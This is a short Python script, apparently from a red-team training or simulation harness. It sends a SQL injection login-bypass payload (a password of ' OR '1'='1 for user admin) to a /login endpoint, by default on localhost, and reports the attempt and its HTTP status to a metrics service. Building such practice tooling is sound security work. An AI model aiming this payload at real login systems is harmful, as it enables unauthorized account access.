from datetime import datetime, timezone
import os

import requests

from common.events_client import emit_event


def utc_now_iso() -> str:
    return datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")


def run_red_episode(
    episode_id: str = "ep-0001",
    site: str = "shop",
    app_base_url: str | None = None,
    metrics_base_url: str | None = None,
) -> dict[str, object]:
    app_url = app_base_url or os.getenv("APP_BASE_URL", "http://localhost:5000")
    metrics_url = metrics_base_url or os.getenv("METRICS_BASE_URL", "http://localhost:8000")
    target = "/login"
    payload = {"username": "admin", "password": "' OR '1'='1"}

    emit_event(
        metrics_url,
        {
            "ts": utc_now_iso(),
            "episode_id": episode_id,
            "actor": "red",
            "site": site,
            "action": "exploit",
            "meta": {"attack": "sqli", "target": target, "phase": "start"},
        },
    )

    response = requests.post(app_url.rstrip("/") + target, data=payload, timeout=10)

    emit_event(
        metrics_url,
        {
            "ts": utc_now_iso(),
            "episode_id": episode_id,
            "actor": "red",
            "site": site,
            "action": "exploit",
            "meta": {
                "attack": "sqli",
                "target": target,
                "phase": "result",
                "http_status": response.status_code,
            },
        },
    )

    return {"status_code": response.status_code, "response_text": response.text}


if __name__ == "__main__":
    result = run_red_episode()
    print("[RED]", result)

